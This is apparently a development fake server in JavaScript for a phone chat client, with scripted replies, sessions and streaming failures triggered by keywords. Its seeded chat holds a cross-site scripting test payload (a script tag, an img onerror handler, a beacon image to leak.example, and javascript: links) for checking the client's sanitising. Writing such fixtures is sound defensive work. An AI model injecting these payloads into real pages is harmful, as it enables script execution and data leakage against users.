// A stand-in for Open Harness Server: the contract of docs/server.md with scripted answers.
// For development and checks only; nothing here is secret or kept.
//
//   npm run dev:mobile              the client from source, with this server behind /api
//   node mobile/dev-server.mjs      serves the built client from dist-mobile/ on port 8741
//
// Sign in as "lan" with password "test-password-1", or join with code "TEST-CODE-0001".
// Words in a question choose what happens: /queue, /search, /slow, /long, /drop (cuts the
// connection again and again), /fail, /429, /401, /413, /busy, /lost (accepts the message but
// the reply never arrives).
import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { extname, join, normalize } from "node:path";
import { fileURLToPath } from "node:url";
import { randomUUID } from "node:crypto";

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const ANSWER = `Mã một lần (OTP) xác nhận **đúng người** đang đăng nhập:

1. Bạn nhập tên và mật khẩu.
2. Máy chủ gửi mã qua SMS hoặc ứng dụng xác thực.
3. Bạn nhập mã trước khi mã hết hạn, thường là 30 giây.

| Cách nhận mã | Độ an toàn |
| --- | --- |
| SMS | Trung bình |
| Ứng dụng xác thực | Cao |

\`\`\`python
import pyotp
print(pyotp.TOTP("BASE32SECRET").now())
\`\`\`

Xem thêm tại [trang của NIST](https://pages.nist.gov/800-63-3/).`;
const UNSAFE = `Thử nội dung nguy hiểm:

<script>window.hacked = true</script><img src="https://leak.example/a.png" onerror="window.hacked = true">

![biểu đồ](https://leak.example/chart.png?q=bi-mat) và [bấm đây](javascript:alert(1)).`;

export function createFakeServer({ delay = 45 } = {}) {
  const people = new Map([["lan", { name: "lan", password: "test-password-1", chats: new Map(), keys: [], sessions: new Map() }]]);
  const codes = new Map([["TEST-CODE-0001", "minh"]]);
  const sessions = new Map(); // token -> person
  const runs = new Map();

  const lan = people.get("lan");
  const old = Date.now() - 26 * 3600_000;
  const seed = (title, updated, messages) => { const id = randomUUID(); lan.chats.set(id, { id, title, updated, messages, run: null }); };
  seed("Đăng nhập bằng mã một lần hoạt động thế nào?", Date.now() - 600_000, [
    { id: randomUUID(), role: "user", text: "Đăng nhập bằng mã một lần hoạt động thế nào?", status: "done", created: Date.now() - 660_000 },
    { id: randomUUID(), role: "assistant", text: ANSWER, model: "qwen3-vl:8b", status: "done", created: Date.now() - 600_000,
      sources: [{ title: "Digital Identity Guidelines", url: "https://pages.nist.gov/800-63-3/" }, { title: "Bad link", url: "javascript:alert(1)" }] },
  ]);
  seed("Tóm tắt biên bản họp tuần với phòng kế toán và phòng nhân sự", old, [
    { id: randomUUID(), role: "user", text: "Tóm tắt ảnh này", status: "done", created: old - 9000, images: 2 },
    { id: randomUUID(), role: "assistant", text: "Cuộc họp thống nhất ba việc", model: "granite4:3b", status: "stopped", created: old },
  ]);
  seed("Nội dung không an toàn", old - 9 * 86_400_000, [
    { id: randomUUID(), role: "user", text: "Thử", status: "done", created: old },
    { id: randomUUID(), role: "assistant", text: UNSAFE, model: "granite4:3b", status: "done", created: old },
  ]);
  lan.sessions.set("other", { id: "d-other", device: "iPad, Safari", last_used: old });
  lan.keys.push({ id: "k-1", label: "Laptop ở công ty", created: old, last_used: null });

  const emit = (run, event) => {
    run.events.push(event);
    if (event.type === "done" || event.type === "failed") run.ended = true;
    for (const wake of run.waiting.splice(0)) wake();
  };

  async function answer(run, chat, text, model) {
    const has = (word) => text.includes(word);
    const finish = (status, body, extra = {}) => {
      const message = { id: run.messageId, role: "assistant", text: body, model, status, created: Date.now(), ...extra };
      const at = chat.messages.findIndex((item) => item.id === message.id);
      chat.messages[at] = message;
      chat.run = null;
      chat.updated = Date.now();
      emit(run, status === "failed" ? { type: "failed", error: message.error } : { type: "done", message });
    };
    if (has("/queue")) for (const position of [3, 2, 1]) {
      emit(run, { type: "queued", position });
      for (let i = 0; i < 30 && !run.stop; i++) await sleep(delay);
    }
    if (run.stop) return finish("stopped", "");
    emit(run, { type: "started" });
    await sleep(delay * 4);
    const sources = [{ title: "Digital Identity Guidelines", url: "https://pages.nist.gov/800-63-3/" }];
    if (has("/search")) {
      emit(run, { type: "step", kind: "search", text: "mã xác thực một lần là gì" });
      await sleep(delay * 25);
      emit(run, { type: "step", kind: "read", text: "https://pages.nist.gov/800-63-3/sp800-63b.html" });
      await sleep(delay * 25);
      emit(run, { type: "sources", items: sources });
    }
    emit(run, { type: "thinking" });
    await sleep(delay * (has("/slow") ? 60 : 10));
    const full = has("/long") ? Array(8).fill(ANSWER).join("\n\n") : ANSWER;
    let said = "";
    for (const piece of full.match(/[\s\S]{1,7}/g)) {
      if (run.stop) return finish("stopped", said);
      if (has("/fail") && said.length > 120) return finish("failed", said, { error: { code: "upstream", message: "connection refused" } });
      said += piece;
      const message = chat.messages.find((item) => item.id === run.messageId);
      message.text = said;
      emit(run, { type: "delta", text: piece });
      await sleep(has("/slow") ? delay * 4 : delay);
    }
    finish("done", said, has("/search") ? { sources } : {});
  }

  async function stream(request, response, run, from) {
    response.writeHead(200, { "Content-Type": "text/event-stream", "Cache-Control": "no-store", "X-Accel-Buffering": "no" });
    response.write(": hello\n\n");
    let open = true, sent = 0;
    const beat = setInterval(() => response.write(": keep\n\n"), 15_000);
    response.on("close", () => { open = false; clearInterval(beat); for (const wake of run.waiting.splice(0)) wake(); });
    for (let at = Math.max(0, from); open; at++) {
      while (open && at >= run.events.length && !run.ended) await new Promise((resolve) => run.waiting.push(resolve));
      if (!open || at >= run.events.length) break;
      const bytes = Buffer.from(`id: ${at}\ndata: ${JSON.stringify(run.events[at])}\n\n`);
      const middle = Math.floor(bytes.length / 2) + 1; // cuts lines and letters in two
      response.write(bytes.subarray(0, middle));
      await sleep(1);
      if (run.drop && ++sent > 9) { response.destroy(); return; } // half an event has gone out
      response.write(bytes.subarray(middle));
    }
    clearInterval(beat);
    if (open) response.end();
  }

  async function handle(request, response) {
    const url = new URL(request.url, "http://localhost");
    const path = url.pathname.slice(5).split("/").map(decodeURIComponent);
    const route = `${request.method} ${path[0]}`;
    const json = (status, body, headers = {}) => {
      response.writeHead(status, { ...(body === undefined ? {} : { "Content-Type": "application/json" }), "Cache-Control": "no-store", ...headers });
      response.end(body === undefined ? undefined : JSON.stringify(body));
    };
    const fail = (status, code, headers) => json(status, { error: { code, message: `fake: ${code}` } }, headers);
    let body = {};
    if (request.method !== "GET") {
      if (request.headers["x-open-harness"] !== "1") return fail(403, "forbidden");
      const parts = [];
      for await (const part of request) parts.push(part);
      try { body = parts.length ? JSON.parse(Buffer.concat(parts).toString("utf8")) : {}; } catch { return fail(400, "bad_request"); }
    }
    const token = /(?:^|; )oh_session=([^;]+)/.exec(request.headers.cookie ?? "")?.[1];
    const signIn = (person, device) => {
      const fresh = randomUUID();
      sessions.set(fresh, person);
      person.sessions.set(fresh, { id: randomUUID(), device: device || "Web", last_used: Date.now() });
      json(200, { name: person.name }, { "Set-Cookie": `oh_session=${fresh}; HttpOnly; SameSite=Strict; Path=/` });
    };
    const longEnough = (password) => typeof password === "string" && [...password].length >= 10 && [...password].length <= 128;

    if (route === "GET info") return json(200, { name: "Open Harness Server", version: "0.1.0", signed_in: sessions.has(token) });
    if (route === "POST login") {
      await sleep(200);
      const person = people.get(body.name);
      if (body.name === "wait") return fail(429, "too_many", { "Retry-After": "120" });
      if (!person || person.password !== body.password) return fail(401, "wrong_login");
      return signIn(person, body.device);
    }
    if (route === "POST join") {
      if (!codes.has(body.code)) return fail(401, "wrong_login");
      if (!longEnough(body.password)) return fail(400, "bad_request");
      const name = codes.get(body.code);
      codes.delete(body.code);
      people.set(name, { name, password: body.password, chats: new Map(), keys: [], sessions: new Map() });
      return signIn(people.get(name), body.device);
    }

    const me = sessions.get(token);
    if (!me) { sessions.delete(token); return fail(401, "signed_out"); }
    me.sessions.get(token).last_used = Date.now();
    const chat = path[0] === "chats" && path[1] ? me.chats.get(path[1]) : null;
    if (path[0] === "chats" && path[1] && !chat) return fail(404, "not_found");
    const removeBy = (list, id) => { const at = list.findIndex((item) => item.id === id); if (at < 0) return fail(404, "not_found"); list.splice(at, 1); json(204); };

    switch (route) {
      case "POST logout": sessions.delete(token); me.sessions.delete(token); return json(204, undefined, { "Set-Cookie": "oh_session=; Max-Age=0; Path=/" });
      case "GET me": return json(200, { name: me.name, keys: me.keys, devices: [...me.sessions].map(([key, item]) => ({ ...item, current: key === token })) });
      case "POST password":
        if (me.password !== body.old) return fail(401, "wrong_login");
        if (!longEnough(body.new)) return fail(400, "bad_request");
        me.password = body.new;
        for (const key of [...me.sessions.keys()]) if (key !== token) { me.sessions.delete(key); sessions.delete(key); }
        return json(204);
      case "DELETE devices": {
        const found = [...me.sessions].find(([, item]) => item.id === path[1]);
        if (!found) return fail(404, "not_found");
        me.sessions.delete(found[0]); sessions.delete(found[0]);
        return json(204);
      }
      case "POST keys": {
        const key = { id: randomUUID(), label: body.label, created: Date.now(), last_used: null };
        me.keys.push(key);
        return json(200, { id: key.id, label: key.label, key: `oh_fake-${randomUUID()}` });
      }
      case "DELETE keys": return removeBy(me.keys, path[1]);
      case "DELETE me":
        if (path[1] !== "data") return fail(404, "not_found");
        if (me.password !== body.password) return fail(401, "wrong_login");
        me.chats.clear();
        return json(204);
      case "GET models": return json(200, { default: "qwen3-vl:8b", models: [{ id: "qwen3-vl:8b", name: "qwen3-vl:8b", vision: true }, { id: "granite4:3b", name: "granite4:3b", vision: false }] });
      case "GET runs": {
        const run = runs.get(path[1]);
        return run?.owner === me ? stream(request, response, run, Number(url.searchParams.get("from") ?? 0)) : fail(404, "not_found");
      }
      case "POST runs": {
        const run = runs.get(path[1]);
        if (run?.owner !== me) return fail(404, "not_found");
        run.stop = true;
        return json(204);
      }
      case "GET chats":
        if (chat) return json(200, { id: chat.id, title: chat.title, messages: chat.messages, run: chat.run });
        return json(200, { chats: [...me.chats.values()].sort((a, b) => b.updated - a.updated).map(({ id, title, updated, run }) => ({ id, title, updated, running: Boolean(run) })) });
      case "PATCH chats": chat.title = body.title; return json(204);
      case "DELETE chats": me.chats.delete(chat.id); return json(204);
      case "POST chats": {
        if (!chat) { const id = randomUUID(); me.chats.set(id, { id, title: "", updated: Date.now(), messages: [], run: null }); return json(200, { id }); }
        const text = String(body.text ?? "");
        if (text.includes("/429")) return fail(429, "too_many", { "Retry-After": "20" });
        if (text.includes("/401")) { sessions.delete(token); me.sessions.delete(token); return fail(401, "signed_out"); }
        if (text.includes("/413") || Buffer.byteLength(text) > 32 * 1024) return fail(413, "too_large");
        if (chat.run || text.includes("/busy")) return fail(409, "busy");
        for (const image of body.images ?? []) {
          const bytes = Buffer.from(image.data, "base64");
          if (image.type !== "image/jpeg" || bytes[0] !== 0xff || bytes[1] !== 0xd8 || bytes.includes("Exif")) return fail(400, "bad_request");
        }
        const run = { id: randomUUID(), owner: me, events: [], waiting: [], messageId: randomUUID(), drop: text.includes("/drop"), stop: false, ended: false };
        runs.set(run.id, run);
        chat.title ||= text.slice(0, 60);
        chat.updated = Date.now();
        chat.run = run.id;
        chat.messages.push({ id: randomUUID(), role: "user", text, status: "done", created: Date.now(), ...(body.images?.length ? { images: body.images.length } : {}) });
        chat.messages.push({ id: run.messageId, role: "assistant", text: "", model: body.model, status: "running", created: Date.now() });
        void answer(run, chat, text, body.model);
        if (text.includes("/lost")) { response.destroy(); return; }
        return json(202, { run: run.id });
      }
      default: return fail(404, "not_found");
    }
  }
  return { handle };
}

const TYPES = { ".html": "text/html; charset=utf-8", ".js": "text/javascript", ".css": "text/css", ".png": "image/png", ".woff2": "font/woff2", ".webmanifest": "application/manifest+json" };
// Stricter than the real server has to be, so the checks show what the client can live with.
const POLICY = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; font-src 'self'; connect-src 'self'; manifest-src 'self'; worker-src 'self'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'";

/** The built client and the scripted API on one address. */
export function serveBuilt({ port = 8741, dir = fileURLToPath(new URL("../dist-mobile/", import.meta.url)), ...options } = {}) {
  const fake = createFakeServer(options);
  const server = createServer(async (request, response) => {
    if (request.url.startsWith("/api/")) return void fake.handle(request, response).catch((error) => { console.error(error); response.destroy(); });
    const name = new URL(request.url, "http://localhost").pathname;
    const file = normalize(join(dir, name === "/" ? "index.html" : name));
    try {
      if (!file.startsWith(normalize(dir))) throw new Error("outside");
      const bytes = await readFile(file);
      response.writeHead(200, {
        "Content-Type": TYPES[extname(file)] ?? "application/octet-stream", "Content-Security-Policy": POLICY, "X-Content-Type-Options": "nosniff",
        "Cache-Control": name.startsWith("/assets/") ? "public, max-age=31536000, immutable" : "no-cache",
      });
      response.end(bytes);
    } catch {
      response.writeHead(404).end();
    }
  });
  return new Promise((resolve) => server.listen(port, "127.0.0.1", () => resolve(server)));
}

if (process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1]) {
  const port = Number(process.env.PORT ?? 8741);
  await serveBuilt({ port });
  console.log(`Built phone client with the scripted server: http://localhost:${port}`);
}
